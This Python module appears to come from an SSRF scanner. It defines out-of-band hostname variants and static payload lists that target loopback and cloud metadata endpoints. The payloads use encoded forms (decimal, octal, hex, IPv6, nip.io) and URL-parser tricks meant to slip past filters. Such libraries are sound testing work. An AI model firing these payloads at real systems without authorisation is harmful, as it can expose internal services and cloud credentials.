"""Predefined SSRF payload library — the gap found 2026-12-14 comparing
this tool against the 8 originally-reviewed tools properly (raw source,
not READMEs): confirm previously injected exactly ONE value per candidate
(a plain https:// canary URL, or one httpworkbench hostname). Real
scanners carry a library of VALUE forms, applied across positions — that's
what was actually missing, not position coverage (which this tool already
exceeds all 8 on: SPA crawling, GraphQL, multipart).

Two independent batteries, because they test two different things:

  oob_value_forms()      — variant FORMS of our OWN correlatable OOB
                            hostname (bare, scheme, port, userinfo, trailing
                            dot). Tests whether the sink's own URL-handling
                            code accepts a shape the "happy path" test
                            didn't. Every form still resolves to OUR
                            instance, so a hit is a real confirmed finding.

  internal_target_payloads() — STATIC values pointing at real
                            loopback/cloud-metadata targets, in encoded
                            forms meant to slip past a naive string-match
                            filter. These do NOT correlate via OOB (we
                            don't own 127.0.0.1 or 169.254.169.254) — a
                            "hit" here is a response-differential signal
                            only (see confirm/internal_probe.py), not a
                            confirmed finding on its own. Source for the
                            whole battery: PayloadsAllTheThings, "Server
                            Side Request Forgery" README (swisskyrepo),
                            sections "Bypassing Filters" and "Exploitation
                            via URL Scheme" — read from the raw file
                            2026-12-14, not from memory of the earlier
                            tool-comparison pass that missed it the first
                            time.
"""
from __future__ import annotations


def oob_value_forms(host: str) -> list[tuple[str, str]]:
    """(label, value) pairs — every value still resolves to `host`
    (an httpworkbench instance hostname, no scheme), so any hit on any
    of them is a real, confirmed finding. The label becomes the path on
    the shared instance, which is how a single poll disambiguates which
    form actually fired (see confirm/httpworkbench.py)."""
    return [
        ("bare_hostname", host),
        ("http_scheme", f"http://{host}/v/http_scheme"),
        ("https_scheme", f"https://{host}/v/https_scheme"),
        ("explicit_port_80", f"http://{host}:80/v/explicit_port_80"),
        ("trailing_dot", f"http://{host}./v/trailing_dot"),
        ("userinfo_prefix", f"http://x@{host}/v/userinfo_prefix"),
    ]


# (label, value) — value is the literal string to inject; %HOST% is
# substituted with the injection target's own real hostname where a
# payload is self-referential (the URL-parsing-discrepancy tricks).
INTERNAL_TARGET_PAYLOADS: list[tuple[str, str]] = [
    ("localhost", "http://localhost/"),
    ("loopback_ip", "http://127.0.0.1/"),
    ("unspecified_ip", "http://0.0.0.0/"),
    ("short_loopback", "http://127.1/"),
    ("cidr_loopback_variant", "http://127.0.1.3/"),
    ("decimal_loopback", "http://2130706433/"),
    ("octal_loopback", "http://0177.0.0.1/"),
    ("hex_loopback", "http://0x7f000001/"),
    ("ipv6_loopback", "http://[::1]/"),
    ("ipv6_v4mapped_loopback", "http://[::ffff:127.0.0.1]/"),
    ("ip6_localhost_hostname", "http://ip6-localhost/"),
    ("aws_gcp_azure_metadata", "http://169.254.169.254/latest/meta-data/"),
    ("decimal_metadata", "http://2852039166/"),
    ("hex_metadata", "http://0xa9fea9fe/"),
    ("alibaba_metadata", "http://100.100.100.200/latest/meta-data/"),
    ("nip_io_metadata", "http://169.254.169.254.nip.io/latest/meta-data/"),
    ("localtest_me", "http://localtest.me/"),
    ("dotlocalhost_tld", "http://ssrf-recon-probe.localhost/"),
]

# The URL-parsing-discrepancy battery (Orange Tsai, Black Hat 2017) needs
# a second, attacker-controlled-looking authority segment to demonstrate a
# parser disagreement — kept separate since it's a different shape of test
# (always paired against the SAME internal target, varying only how the
# authority component is split) rather than a flat value list.
URL_PARSER_DISCREPANCY_PAYLOADS: list[tuple[str, str]] = [
    ("backslash_at", "http://127.1.1.1:80\\@127.2.2.2:80/"),
    ("double_at", "http://127.1.1.1:80\\@@127.2.2.2:80/"),
    ("colon_double_at", "http://127.1.1.1:80:\\@@127.2.2.2:80/"),
    ("hash_at", "http://127.1.1.1:80#\\@127.2.2.2:80/"),
    ("missing_slashes", "http:127.0.0.1/"),
]
